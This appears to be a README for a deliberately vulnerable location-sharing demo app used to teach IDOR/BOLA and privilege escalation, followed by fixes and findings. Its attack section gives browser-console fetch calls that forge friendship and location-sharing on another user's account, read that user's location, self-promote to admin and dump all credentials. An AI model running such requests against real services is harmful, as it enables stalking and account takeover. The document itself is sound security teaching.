# GeoTrace & IDOR/BOLA & privilege escalation demo

- **`main`** vulnerable build, for showing the attacks
- **`fixed`** same app, with ownership checks added, for showing the fix

## 1. Project Setup

In the terminal, run:
```
npm install
npm run seed
npm run dev
```
This will create the localhost site on port 3000.

## 1.1. Seed Database

| table             | what a row means |
|-------------------|------------------|
| `users`           | one account: `id SERIAL`, username, password, display name, role, last lat/lng, `location_on` |
| `friendships`     | `(owner_id, friend_id)`: friend_id is on owner_id's friend list |
| `location_shares` | `(owner_id, viewer_id)`: owner_id shares live location with viewer_id |

- user ids are serial on purpose, so the IDOR is easy to show. The serial ID is not the bug, but the lack of ownership checking, which is what the `fixed` branch changes.

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

# 2. Security Problem
## 2.1. How the app is supposed to work
1. log in with your regular account
2. search for friends and add them
3. your profile lists your friends and lets you toggle whether you want to share your live location with them. The "Start sharing" button will ask permission to access your location to stream your coordinates over a Socket.IO room called `location-[your ID]`.
4. If a friend shares their location with you, on their page you'll see a "View live location" button that will fetch their last known position and joins their Socket.IO room for live updates on a Leaflet map


Each one of these actions is implemented as a normal API call that takes the user's ID from the URL path or request body (like `POST /api/users/:id/friends`, or `POST /api/users:id/share`). On the `main` branch, two of those routes check that someone is logged in, but doesn't check if the ID in the URL matches the ID of the current session's user who is making that call. So it's missing that user comparison, which is why it can be exploited.

The attack happens at those two write endpoints (`/friends` and `/share`), where it doesn't stop an attacker from forging both of those calls using someone else's ID.

# 3. Attacks
## 3.1. Horizontal attack
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

## 3.2. Vertical attack

Change Bob's role to admin
```
fetch('/api/users/2', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

Verify he can see everyone's credentials:
```
fetch('/api/admin/users?admin=true', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```

# 4. Defense
The fix is this function:
```
function requireSelf(req, res, next) {
  if (Number(req.params.id) !== req.session.userId) {
    return res.status(403).json({ error: 'You can only do this for your own account' });
  }
  next();
}
```
The issue before is that every route implicitly trusts the ID of the request as the identity of the current session's user instead of actually checking it against the current session user ID to see who it actually is.


## 4.1. Route by Route
### 4.1.1. `GET /api/users/:id`  
```
app.get('/api/users/:id', requireLogin, ah(async (req, res) => {
  const u = await db.getUserById(req.params.id);
  if (!u) return res.status(404).json({ error: 'Not found' });
  if (Number(req.params.id) === req.session.userId) return res.json(u);
  res.json(publicUser(u));
}));
```
// the full private record of the user in :id is only
// accessible if the current session user is that person
// everyone else gets just the public fields only

Now returns only the full private record of the user in `:id` only if the current session user is that person. Everyone else's record just shows the public fields only. This stops the BOLA where any logged-in user could pull anyone's full record.

### 4.1.2. `GET /api/users/:id/location`
```
app.get('/api/users/:id/location', requireLogin, ah(async (req, res) => {
  const u = await db.getUserById(req.params.id);
  if (!u) return res.status(404).json({ error: 'Not found' });
  const isOwner = Number(req.params.id) === req.session.userId;
  if (!isOwner && !canViewLocation(u, req.session.userId)) {
    return res.status(403).json({ error: 'This user has not shared their location with you' });
  }
  res.json({ lat: u.lat, lng: u.lng, locationOn: u.locationOn });
}));
```
Now, the location is only readable to the current session user if they are the one making the call OR by a friend that they explicitly shared their location with.

### 4.1.3. `POST /api/users/:id/friends`
```
app.post('/api/users/:id/friends', requireLogin, requireSelf, ah(async (req, res) => {
  const owner = await db.addFriend(req.params.id, req.body.friendId);
  if (!owner) return res.status(404).json({ error: 'Not found' });
  res.json(owner);
}));
```
You can only add friends to your own list now.

### 4.1.4. `POST /api/users/:id/share`
```
app.post('/api/users/:id/share', requireLogin, requireSelf, ah(async (req, res) => {
  const { friendId, share } = req.body || {};
  const owner = await db.getUserById(req.params.id);
  if (!owner) return res.status(404).json({ error: 'Not found' });
  if (!owner.friends.includes(Number(friendId))) {
    return res.status(400).json({ error: 'You can only share your location with a friend' });
  }
  const updated = await db.setSharing(req.params.id, friendId, !!share);
  res.json(updated);
}));

```
Only you can set your own sharing preferences (if you are the current session user).

### 4.1.5. `GET /api/admin/users`
```
app.get('/api/admin/users', requireLogin, requireRole('admin'), ah(async (req, res) => {
  res.json(await db.getAllUsers());
}));
```
Now checks for the current session user's role instead of relying on the query flag.

# 5. Major Findings
## 5.1. Horizontal IDOR/BOLA on Relationships and Sharing Endpoints
**Vulnerability**: The `friends` and `shareLocation` endpoints made sure that the user was logged in, but didn't verify ownership to check if the user calling those endpoints were actually the ones in the URL parameter.  

**Impact**: So any authenticated user can forge friend additions and toggle location sharing on another user's account, which gets around the intended consent controls to see another user's location.

**Fix**: We have to enforce ownership checks and make sure that another user is actually in the Friends list before allowing location sharing.

## 5.2. Horizontal BOLA/Excessive Data Exposure
**Vulnerability**: The `GET` request for the user list returned the full user records to any logged-in user, instead of restricting private data to just the account owner.

**Impact**: Authenticated users can see private account attributes of other users.

**Fix**: We only return the full records of the account owner, and every other user records gets filtered to just public info.

## 5.3. Vertical Privilage Escalation via Mass Assignment
**Vulnerability**: The `PATCH` users endpoint allows modifying the `role` attribute without blocking privilaged field updates by non-admins.

**Impact**: A standard user, like Bob, can change his role to `admin`, which will unlock admin privilages.

**Fix**: We check to see if the user making the request (the current session user) is already an admin or not, and we explicitly whitelist fields that the endpoint can and can't modify.

## 5.4. Client-Controlled Auth Flag on Admin Endpoint
**Vulnerability**: The `GET` admin endpoint relies on a client-query parameter to see if `admin = true` instead of checking the server-side session role.

**Impact**: Even without full role escalation, the authorization decisions were tied to caller-controlled request input instead of the current session user's actal role.

**Fix**: We have to enforce that the user is logged in and that they're already an admin based on their server-side role.